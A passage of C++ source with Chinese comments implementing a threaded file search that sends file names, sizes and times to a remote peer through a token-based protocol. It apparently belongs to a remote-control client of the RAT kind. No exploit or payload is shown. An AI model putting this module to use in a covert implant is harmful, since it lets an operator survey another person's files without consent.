				memcpy(lpBuffer + dwOffset, &fd.nFileSizeHigh, sizeof(DWORD));
				memcpy(lpBuffer + dwOffset + 4, &fd.nFileSizeLow, sizeof(DWORD));
				dwOffset += 8;

				// 最后访问时间 8 字节
				memcpy(lpBuffer + dwOffset, &fd.ftLastWriteTime, sizeof(FILETIME));
				dwOffset += 8;

				if (dwOffset > 1)
				{
					lpBuffer[0] = TOKEN_SEARCH_FILE_LIST;

					lpBuffer = (LPBYTE)LocalReAlloc(lpBuffer, dwOffset, LMEM_ZEROINIT | LMEM_MOVEABLE);

					Send(lpBuffer, (UINT)LocalSize(lpBuffer));
					Sleep(10);
					LocalFree(lpBuffer);
				}
			}
		}
	} while (FindNextFile(hSearch, &fd) && !bIsStopSearch);

	FindClose(hSearch);
}
//文件搜索线程
void WINAPI CFileManager::FindFileThread(LPVOID lparam)
{
	CFileManager* pThis = (CFileManager*)lparam;
	pThis->FindFileInDir(pThis->filesearch.SearchPath, pThis->filesearch.SearchFileName, pThis->filesearch.bEnabledSubfolder);
	pThis->SendToken(TOKEN_SEARCH_FILE_FINISH);
}
//停止文件搜索
void CFileManager::StopSearchTheard()
{
	if (bIsStopSearch)
		return;
	bIsStopSearch = TRUE;
	WaitForSingleObject(m_hWorkThread, INFINITE);
	CloseHandle(m_hWorkThread);
}
//创建文件搜索线程
void CFileManager::SendSearchFilesList(LPCTSTR str)
{
	bIsStopSearch = FALSE;
	memcpy(&filesearch, str, sizeof(FILESEARCH));

	m_hWorkThread = CreateThread(NULL,
		0,
		(LPTHREAD_START_ROUTINE)FindFileThread,
		(LPVOID)this,
		0,
		NULL
	);
}




